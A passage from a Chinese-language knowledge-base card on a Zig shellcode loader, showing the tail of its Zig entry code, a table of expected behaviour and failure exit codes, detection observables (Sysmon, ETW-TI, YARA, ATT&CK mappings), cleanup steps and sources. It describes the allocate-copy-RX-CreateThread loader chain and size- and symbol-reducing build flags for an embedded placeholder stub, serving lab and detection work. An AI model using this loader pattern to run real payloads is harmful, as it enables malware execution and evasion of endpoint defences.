        fatalLog(exit_net_internal, "E_INTERNAL", "aborted: cannot read arguments");
        return exit_net_internal;
    };
    var opts = Options{};
    // 参数层先失败即返回，不读取配置、不创建内存页。
    parseArgs(args, &opts) catch |err| {
        const m = mapError(err);
        fatalLog(m.code, m.short, "aborted: argument error");
        return m.code;
    };
    // --help 短路退出，不读取 <CONFIG_FILE>，也不触发任何 Win32 调用。
    if (opts.help) {
        printUsage();
        return exit_ok;
    }
    // 配置合并与校验；成功后 g_log_level 已按最终值过滤。
    loadConfig(alloc, &opts) catch |err| {
        const m = mapError(err);
        fatalLog(m.code, m.short, "aborted: config rejected");
        return m.code;
    };
    emitLog(.INFO, "config.loaded", exit_ok, "configuration merged: cli > env > json > default", null, null, null);
    // --selftest 只做只读载荷检查，不进入 Win32 路径。
    if (opts.selftest) {
        runSelftest() catch |err| {
            const m = mapError(err);
            fatalLog(m.code, m.short, "aborted: selftest failed");
            return m.code;
        };
        return exit_ok;
    }
    // 正式路径：分配→复制→RX→建线程→等待→清理。
    executeLocal() catch |err| {
        const m = mapError(err);
        fatalLog(m.code, m.short, "aborted");
        return m.code;
    };
    emitLog(.INFO, "loader.ok", exit_ok, "shellcode thread finished and memory released", null, null, null);
    return exit_ok;
}

// main：入口；把 run 的返回值透传给进程退出码，不额外吞掉或改写结果。
pub fn main() void {
    // 统一在 run 内完成错误日志与清理，main 只负责进程退出码。
    std.process.exit(run());
}
```

条件：见卡头前提；`run` 需进程可读 `argv` 与 `CSKF_*` 环境变量、`stderr` 可写；`--help` 不读配置直接退出 0；`--selftest` 只读检查，显式配置缺失/参数或枚举错误退出 1，JSON/字段类型错误退出 3，配置权限拒绝退出 4，未预期内部错误兜底退出 2。

检测/噪声：`--help` 与成功自检均不分配可执行页、不创建线程；正式路径的 `fatal` 日志只含短码与简短原因，不含配置原文、载荷字节或绝对地址；进程启动本身产生 Sysmon 1/4688（含命令行）事件，`run` 自身的日志写入 `stderr` 不产生系统遥测。

## 预期行为与失败分支

默认执行路径（无参数、无配置文件）：未显式指定 `--config` 且 `CSKF_CONFIG` 为空时按 `./cskf.json` 解析，默认文件不存在时记一条 WARN 并回落到 `INFO`；随后 `payload.embedded` 记录嵌入长度与摘要前缀，`VirtualAlloc` 分配 `MEM_COMMIT | MEM_RESERVE` + `PAGE_READWRITE` 私有页，`@memcpy` 写入测试桩，`VirtualProtect` 翻为 `PAGE_EXECUTE_READ`，`CreateThread` 创建本进程线程，`WaitForSingleObject(INFINITE)` 等待返回 `.OBJECT_0`，`GetExitCodeThread` 读取退出码（`31 C0 C3` 对应 0，非 0 只写 `msg`），`CloseHandle` 关闭句柄，`VirtualProtect` 降回 `PAGE_READWRITE` 后清零并 `VirtualFree(MEM_RELEASE)`，最终输出 `loader.ok` 并退出 0（`E_OK`）。预期日志顺序为 `config.loaded`、`payload.embedded`、`mem.alloc.rw`、`mem.copy`、`mem.protect.rx`、`thread.create`、`thread.wait`、`mem.cleanup`、`loader.ok`（配置文件存在时在前部多一条 `config.load`）。

`--selftest` 只合并配置并检查编译期嵌入字节，不进入 Win32 路径；`stdout` 输出可迁移摘要，形式为 `selftest ok: len=<N> sha256[0:8]=<8 位十六进制> entropy_milli=<数值> no_memory_write=1`，并在 `stderr` 写 `selftest.payload` 与 `selftest.ok`，退出 0（`E_OK`）。`--help` 打印用法到 `stderr` 后退出 0，不读取 `<CONFIG_FILE>`、不计算摘要、不分配内存页。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `-h` | 打印用法后退出，不读配置、不调用 Win32 API | 0 | `E_OK`（无 JSONL 日志） |
| `--selftest` | 校验嵌入长度、摘要前缀与熵，`stdout` 输出摘要并写 `selftest.*` 日志；不分配可执行页、不建线程 | 0 | `E_OK`（`selftest.payload`/`selftest.ok`） |
| 正常执行 | `VirtualAlloc(RW)` → `@memcpy` → `VirtualProtect(RX)` → `CreateThread` → `WaitForSingleObject(INFINITE)` 返回 `.OBJECT_0` → 关句柄、降 RW、清零、`VirtualFree` | 0 | `E_OK`（`mem.alloc.rw`/`mem.copy`/`mem.protect.rx`/`thread.create`/`thread.wait`/`mem.cleanup`/`loader.ok`） |
| 测试桩线程退出码非 0 | 仅把退出码写入 `thread.wait` 的 `msg`，不影响加载器退出码 | 0 | `E_OK` |
| `WaitForSingleObject` 返回 `.FAILED` 或异常状态（`.TIMEOUT`/`.ABANDONED`） | 关闭线程句柄、记 `mem.cleanup_skipped`，**不释放**可能仍在执行的代码页，让进程退出回收 | 2（或按 LastError 为 1/4） | `E_TIMEOUT` 或 `E_INTERNAL`/`E_PERM`/`E_ARG`（按 LastError 归类） |
| 测试桩执行非法指令/访问违规/除零等 | 线程或进程异常终止；可能来不及写 `thread.wait`/`mem.cleanup`/`loader.ok`，由系统事件与进程退出码体现 | 非加载器控制 | 无固定短码（进程异常退出） |
| 嵌入长度不在 1 B–16 MiB | 在分配任何页之前拒绝 | 1 | `E_ARG`（`fatal`） |
| `VirtualAlloc` 失败 | 无页可释放；立即读取 LastError 归类 | 4 / 1 / 2 | `E_PERM`（5/6）、`E_ARG`（87）或 `E_INTERNAL`（其余，如 8/1455） |
| `VirtualProtect(RX)` 失败 | 页仍为 RW，走 `releasePage(..., false)` 清零并 `VirtualFree` | 4 / 1 / 2 | 按 LastError 归类，`fatal` |
| `CreateThread` 失败 | 页为 RX，走 `releasePage(..., true)` 先降 RW 再清零释放 | 4 / 1 / 2 | 按 LastError 归类，`fatal` |
| `VirtualFree` 或清理用 `VirtualProtect(RW)` 失败 | 只记 WARN（`mem.free_failed`/`mem.protect.rw_failed`），不覆盖主退出码 | 维持主流程码 | `E_OK` 主路径仍为 0 |
| 默认 `./cskf.json` 不存在 | 记 `config.default_missing` WARN，继续使用默认级别 | 0 | `E_OK` |
| 显式 `--config` 或非空 `CSKF_CONFIG` 指向文件不存在 | 不继续合并，`fatal` 退出 | 1 | `E_ARG` |
| 配置文件访问被拒 | 不继续合并，`fatal` 退出 | 4 | `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、空文件、超 1 MiB、重复键、顶层非对象 | 文件层/解析层拒绝，不进入执行链 | 3 | `E_JSON`（`fatal`） |
| JSON `log_level` 非字符串 | 字段类型校验失败，不进入执行链 | 3 | `E_VERIFY`（`fatal`） |
| `--log-level`/`CSKF_LOG_LEVEL`/`log_level` 枚举非法 | 参数/配置校验失败，不进入执行链 | 1 | `E_ARG`（`fatal`） |
| JSON 含未知字段 | 忽略未知字段并只累计数量，记一条 `config.unknown_fields` WARN | 0 | `E_OK` |
| 未知参数、缺值、`--config`/`--log-level` 缺参数 | 参数解析拒绝，不读配置、不分配页 | 1 | `E_ARG`（`fatal`） |

## 对应检测观测

以下观测点按清单行「检测观测」、库内 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[PE 格式与加载器：检测映射](../../../../检测响应/内存与执行环境/PE格式与加载器/检测映射.md)、[内存取证与痕迹：检测映射](../../../../检测响应/内存与执行环境/内存取证与痕迹/检测映射.md)、[进程注入家族：检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 与 [YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md) 整理；本卡只做文档核对，**未实际编译、未运行产物、未采集事件**，具体字符串/体积/节熵、事件号与字段以目标 Windows 版本与 Zig 0.13.0 实际产物为准，规则名与阈值**写卡时回填**。

| 观测面 | 具体事件、字段与判读 | 覆盖条件与盲区 |
| --- | --- | --- |
| 静态：体积、符号与导入表 | `zig build-exe -O ReleaseSmall -target x86_64-windows -fstrip` 产物通常很小（几十 KiB 量级，实际随 Zig 版本、标准库调用与是否 `-fsingle-threaded` 变化）；`-fstrip` 后符号表/调试信息极少；PE 导入表精简，主要是 `kernel32.dll` 的少量导出（`VirtualAlloc`、`VirtualProtect`、`CreateThread`、`WaitForSingleObject`、`VirtualFree`、`CloseHandle`、`GetExitCodeThread`、`GetLastError`，以及参数/环境变量/文件解析相关导出），无 MSVC/CRT 运行时 DLL 导入 | 小体积与少导入单独看会与合法小工具混淆，需结合异常导入组合（分配+改保护+建线程）、父进程/命令行、`.rodata` 高熵块与主机行为；准确体积、导入函数集合与节区布局**写卡时回填** |
| 静态：`.rodata` 高熵块与 Zig 残留 | `@embedFile("<SHELLCODE_BIN>")` 把测试桩原始字节放进只读数据节（PE 中通常并入 `.rdata`），在 `.rdata`/`.rodata` 形成一段与普通字符串分布不同的高熵数据块（可用节熵、字节频率或 YARA 规则匹配已知测试桩/特征字节）；Zig 标准库 panic/断言路径可能在 `.rdata` 留下 `zig`、`std` 相关 panic 字符串与 `.zig` 源路径（如标准库文件路径片段）；未加 `-fstrip` 或保留调试信息的对照构建中，PE 可能保留 CodeView/PDB 路径与源码路径，加 `-fstrip` 后应显著减少或消失 | 高熵块与普通压缩数据、资源、证书、随机常量相似，需与 PE 节归属、载荷长度/摘要及运行期私有 RX 页内容关联；panic 字符串与 `.zig` 路径的具体条目、是否在 `ReleaseSmall` 下保留、PDB 路径存放形式均随 Zig 版本与标准库调用变化，**写卡时回填**；YARA 与字符串扫描可能被混淆或裁剪后的测试桩规避 |
| Sysmon 1 / Security 4688 | `EventID 1` `ProcessCreate`：`Image`（`<OUT_EXE>`）、`CommandLine`（含 `--config`/`--log-level`/`--selftest`/`--help`）、`ParentImage`、`User`、`Hashes`、`ProcessGuid`；Windows 安全日志 4688 在启用命令行审核时提供进程创建视角 | 需 Sysmon 1 或 4688 命令行审核启用；只覆盖进程启动，不反映进程内页权限变化；`--help` 与 `--selftest` 也会产生进程创建事件，不能仅凭进程存在判为执行 |
| Sysmon 8（`CreateRemoteThread`）与 Sysmon 10（`ProcessAccess`） | 本卡在自身进程内调用 `CreateThread`，不打开其他进程句柄，**预期不产生 Sysmon 8 与 Sysmon 10**；若观测到 8/10，应优先检查是否有外部注入器、扫描器/调试器访问该进程（`ProcessAccess` 的 `GrantedAccess`、`CallTrace`）或把本链改造成跨进程注入的变体 | 无 8/10 不代表没有执行；本进程线程创建与私有页改保护由内核 ETW/ETW-TI、内存扫描与进程内遥测覆盖，Sysmon 默认不记录页保护切换 |
| 运行期：RW→RX 页翻转与私有可执行页 | 清单行调用产生 `VirtualAlloc` 的 `MEM_PRIVATE`、`MEM_COMMIT` 页，初始 `PAGE_READWRITE`（0x04），复制后 `VirtualProtect` 翻为 `PAGE_EXECUTE_READ`（0x20）；可用 `VirtualQuery`/`VirtualQueryEx` 快照、Volatility `vadinfo`/`malfind` 等观察无模块映像支持的私有可执行 VAD，页大小至少 4 KiB；支持该遥测的 ETW-TI（`Microsoft-Windows-Threat-Intelligence`，需 Anti-Malware PPL 类特权消费者）可见 `NtAllocateVirtualMemory`、`NtProtectVirtualMemory`、`NtCreateThread` 相关事件与调用栈 | Sysmon 无通用页保护/内存分配事件；ETW-TI 默认对普通账户与普通 ETW 会话不可见；RW→RX 窗口很短（本卡等待线程退出后立即释放页），按固定间隔采样可能错过，需与 `mem.protect.rx`/`mem.cleanup` 日志时间戳或 ETW-TI 事件对齐；合法 JIT/压缩运行时也会出现私有可执行页 |
| 运行期：线程创建与进程内执行 | `CreateThread` 在进程内创建线程，`WaitForSingleObject(INFINITE)` 阻塞至线程退出；内核 ETW `Microsoft-Windows-Kernel-Process` 的线程创建/退出事件、ETW-TI 的线程创建事件与句柄/线程对象枚举可覆盖；`GetExitCodeThread` 的退出码只写日志；测试桩异常会体现为进程崩溃/WER 事件或非零退出 | `Microsoft-Windows-Kernel-Process` 需显式订阅，事件号与字段**写卡时回填**；线程生命周期短（3 字节桩约毫秒级），采样与日志需对齐；Shellcode 崩溃时可能没有清理日志 |
| 与日志对齐与误报 | 本程序日志只写 `stderr`：`payload.embedded`（长度/摘要/熵）、`mem.alloc.rw`、`mem.copy`、`mem.protect.rx`、`thread.create`、`thread.wait`、`mem.cleanup`、`loader.ok` 可提供精确时间线；与 Sysmon 1、内存页快照、ETW-TI 按时间戳关联可区分 `--selftest`（无 `mem.alloc.rw`）与正式执行；`mem.cleanup` 前页为 RX，之后页已释放 | 日志在测试者可控的 `stderr`（可能被重定向或丢弃），攻击者也可删除日志，不能作为唯一证据；误报来自开发工具、JIT、打包器、合法加载器与测试脚本，需结合命令行、负载路径、私有 RX 页内容与线程事件综合判断 |
| ATT&CK 与规则方向 | 清单行标注 `T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>）与 `T1106`（Native API，<https://attack.mitre.org/techniques/T1106/>）；本卡实际为**当前进程内**的本地加载器：使用 Win32 API 分配私有页、改保护并创建线程，不跨进程写入也不创建远线程，因此 `T1055` 作为「私有可执行内存承载 shellcode」的家族归类与告警口径，`T1106` 对应本机 Win32 API 调用链；相关形态另见 `T1620`（Reflective Code Loading）与 `T1027`（Obfuscated Files or Information，`-fstrip`/小体积/嵌入数据节收缩静态特征） | 编号与名称仅作出处标注；本卡不实现跨进程注入，不把 `T1055` 的具体子技术（如远线程/APC）套到本卡；库内专属 Sigma/YARA/内存规则条目与规则名**写卡时回填**，不编造已入库规则 |

库内相关材料：[T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[T1055 进程注入子技术对照与关键命令注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)、[Go Shellcode 加载器](../../../../检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md)、[控制通道与远程任务代码卡 README](../README.md)、[免杀与终端规避代码卡 README](../../../../检测响应/免杀与终端规避/代码卡/README.md)。

## 清理与回滚

- **程序内正常清理**：线程成功退出后，`executeLocal` 先调用 `CloseHandle(thread)` 关闭线程句柄，再调用 `releasePage(page, sc.len, true)`：把页面从 `PAGE_EXECUTE_READ` 降回 `PAGE_READWRITE`、`@memset` 清零嵌入字节副本、`VirtualFree(page, 0, MEM_RELEASE)` 释放。清理失败只记 `mem.protect.rw_failed`/`mem.free_failed` 或 `handle.close_failed` WARN，不改变主退出码。若等待失败，源码只关闭句柄并记 `mem.cleanup_skipped`，页面保留到进程退出由内核回收，避免释放仍在执行的代码页。
- **构建产物清理**：删除 `<OUT_EXE>`、同目录生成的 `.pdb`（若保留调试信息构建）与本次对照构建产物；`zig build-exe` 会在本地 `zig-cache` 与 Zig 全局缓存目录写入中间对象与缓存，隔离实验中建议使用独立 `--cache-dir`/`--global-cache-dir` 指向临时目录并在结束后删除，或确认无其他项目共用后再清理。仓库只保留本卡 Markdown 与可选的自写源码说明，不提交 `loader.zig` 编译产物、`.pdb`、`.bin` 样本与日志；自备测试桩原件若在仓库外，删除前确认不是唯一原件。
- **配置与日志清理**：若实验创建了临时 `cskf.json`，确认内容仅为靶场默认值后删除并核对不存在；删除重定向得到的 `stderr`/JSONL 记录（先脱敏再归档或直接删除）。在测试 shell 中清除临时环境变量：PowerShell 执行 `Remove-Item Env:CSKF_* -ErrorAction SilentlyContinue`，Bash 执行 `unset CSKF_CONFIG CSKF_LOG_LEVEL`；复验 `Get-ChildItem Env:CSKF_*` 或 `env | grep '^CSKF_'` 无残留。
- **事件采集与系统状态恢复**：本卡不写注册表、服务、计划任务、证书、防火墙规则或持久化文件，无需对应卸载命令；若实验临时启用 Sysmon/ETW 会话或调整审计策略，按 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 恢复备份配置、停止自建会话并删除采集到的 `.etl`/`.evtx` 副本；复验事件采集配置与测试前一致。
- **复验方法**：重新运行 `<OUT_EXE> --selftest`，期望退出码 0、`stdout` 含 `selftest ok` 与 `no_memory_write=1`、`stderr` 各行为合法 JSONL；用任务管理器或 `Get-Process` 确认无加载器/测试桩线程残留进程；确认输出目录与临时目录无 `<OUT_EXE>`、`.pdb`、`cskf.json`、日志残留；若在测试虚拟机中运行，结束后可直接回滚快照。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头字段、代码单元分段与收尾四节、写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、Zig 版本基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-190 清单行（调用链、前提与占位符、检测观测）及 R-C2X-188/189 对照行。
- [控制通道与远程任务代码卡 README](../README.md)、[控制通道与远程任务 README](../../README.md)、[免杀与终端规避代码卡 README](../../../../检测响应/免杀与终端规避/代码卡/README.md)：目录用途、loader/multi 规划与 R-C2X-188–190 对照（本次按限制只写卡文件，未改 README 与交接表）。
- [Go Shellcode 加载器](../../../../检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md)（R-C2X-42）：同族加载链、日志与失败码设计、Rust/Nim/Zig 对照表；[T1620 与 T1106 反射加载与本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[T1055 进程注入子技术对照与关键命令注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)：ATT&CK 编号与 RW/RX 权限语义。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[PE 格式与加载器：检测映射](../../../../检测响应/内存与执行环境/PE格式与加载器/检测映射.md)、[内存取证与痕迹：检测映射](../../../../检测响应/内存与执行环境/内存取证与痕迹/检测映射.md)、[进程注入家族：检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)：Sysmon 事件号/字段、私有可执行页与节熵/字符串扫描方向、规则目录。

### 官方文档与外部出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本/核对说明 | 许可 |
| --- | --- | --- | --- | --- |
| Zig 0.13.0 Language Reference（`@embedFile`、`@memcpy`、`@ptrCast`/`@alignCast`、构建模式） | Zig Software Foundation | <https://ziglang.org/documentation/0.13.0/> | 本卡锁定 0.13.0；`std.os.windows` 签名按 0.13 标准库口径编写 | Zig 项目 MIT（文档与源码以原站声明为准） |
| Zig Downloads（版本与发布时间） | Zig Software Foundation | <https://ziglang.org/download/> | D02 第 8 节于 2026-12-22 核对当前版本 0.17.1；本卡按清单行锁定 0.13.0 并提示 0.13–0.17 接口差异 | 官方站点与工具许可见页面 |
| VirtualAlloc / VirtualProtect / VirtualFree function | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc>、<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect>、<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualfree> | 分配类型、页保护粒度、`lpflOldProtect` 与 `MEM_RELEASE` 语义 | 文档 CC BY 4.0（以原站声明为准） |
| CreateThread / WaitForSingleObject / GetExitCodeThread / CloseHandle / GetLastError function | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread>、<https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-waitforsingleobject>、<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getexitcodethread>、<https://learn.microsoft.com/en-us/windows/win32/api/handleapi/nf-handleapi-closehandle>、<https://learn.microsoft.com/en-us/windows/win32/api/errhandlingapi/nf-errhandlingapi-getlasterror> | 本进程线程语义、无限等待、退出码、句柄关闭与 LastError；Win32 错误码 5/6/8/87/1455 按官方错误码表归类 | 文档 CC BY 4.0（以原站声明为准） |
| Sysmon | Microsoft Sysinternals | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 事件 1/7/8/10/11 的覆盖范围与字段，配合库内 Sysmon 日志采集 README | Sysmon 使用条款 |
| RFC 3339 | IETF / RFC Editor | <https://www.rfc-editor.org/rfc/rfc3339> | `ts` 字段采用的 UTC 毫秒时间格式 | 文档按 RFC Editor 声明 |
| MITRE ATT&CK：T1055 Process Injection、T1106 Native API（关联 T1620 Reflective Code Loading、T1027 Obfuscated Files or Information） | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/>、<https://attack.mitre.org/techniques/T1106/>、<https://attack.mitre.org/techniques/T1620/>、<https://attack.mitre.org/techniques/T1027/> | 清单行标注 T1055/T1106；在线页面以官方站点当时版本为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| Zig 版 Shellcode 加载器（本卡） | 本项目（R-C2X-190 补写） | 库内 `知识库/网络流量/控制通道与远程任务/代码卡/multi/ZigShellcode加载器.md` | 按 R-C2X-D02 口径编写，Zig 源码为原创 | 项目补写，MIT |

未核实项：在 Zig 0.13.0 下实际编译后的精确产物体积、导入函数集合、`.rdata`/`.rodata` 节熵与 `zig`/`std` panic 字符串/`.zig` 路径清单；不加 `-fstrip` 时 PDB/CodeView 路径的具体存放形式；`-fsingle-threaded` 对体积与导入表的具体影响；`Microsoft-Windows-Kernel-Process` 线程创建事件的精确事件号与字段；ETW-TI `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`/`NtCreateThread` 在本卡短生命周期页上的命中与字段变化；库内本卡专属 Sigma/YARA/内存规则名称与阈值（写卡时回填）。本卡源码未在本机编译或运行，证据状态为「文档核对」；`31 C0 C3`、日志示例中的时间戳/摘要/耗时均为隔离靶场示例或虚构值，不含真实 C2 地址、令牌、凭据、密钥与主机信息。

### 许可

本卡文字与所附 Zig 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Zig、Microsoft Windows API、Sysmon、MITRE ATT&CK、RFC 3339 名称、版本号、事件编号与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方组件与文档按其原许可使用。文中不包含真实 C2 地址、令牌、凭据、密钥与真实恶意代码，构建期与运行期占位符只使用本地隔离靶场路径与自备无害测试桩。

取得日期：2026-12-23。







